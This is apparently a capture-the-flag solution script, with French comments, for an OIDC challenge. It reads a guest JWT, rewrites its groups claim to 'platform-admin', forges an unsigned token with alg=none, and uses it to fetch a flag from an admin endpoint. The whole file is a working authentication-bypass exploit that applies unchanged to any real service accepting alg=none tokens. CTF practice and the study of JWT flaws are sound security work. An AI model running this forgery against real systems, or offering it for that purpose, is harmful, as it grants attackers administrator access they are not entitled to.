#!/usr/bin/env python3
"""artifacts-oidc — forge d'un JWT alg=none avec le groupe admin.
Usage: python3 solve_oidc.py http://<instance-host>:<port>
"""
import base64, json, sys, httpx

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://INSTANCE").rstrip("/")

def b64(b: bytes) -> bytes:
    return base64.urlsafe_b64encode(b).rstrip(b"=")

# 1) Lire le jeton invité pour copier la forme exacte des claims.
guest = httpx.get(BASE + "/token")
print("[*] /token:", guest.status_code, guest.text[:200])
try:
    body = guest.json().get("token") or guest.text.strip()
    payload = json.loads(base64.urlsafe_b64decode(body.split(".")[1] + "=="))
except Exception:
    payload = {"sub": "guest"}

# 2) Élever le groupe.
payload["groups"] = ["platform-admin"]

# 3) Forger alg=none, signature vide.
header = {"alg": "none", "typ": "JWT"}
tok = (b64(json.dumps(header,  separators=(",", ":")).encode()) + b"." +
       b64(json.dumps(payload, separators=(",", ":")).encode()) + b".")

# 4) Zone admin.
r = httpx.get(BASE + "/admin/flag", headers={"Authorization": b"Bearer " + tok})
print("[*] /admin/flag:", r.status_code)
print(r.text)
# -> NCTF{REDACTED}
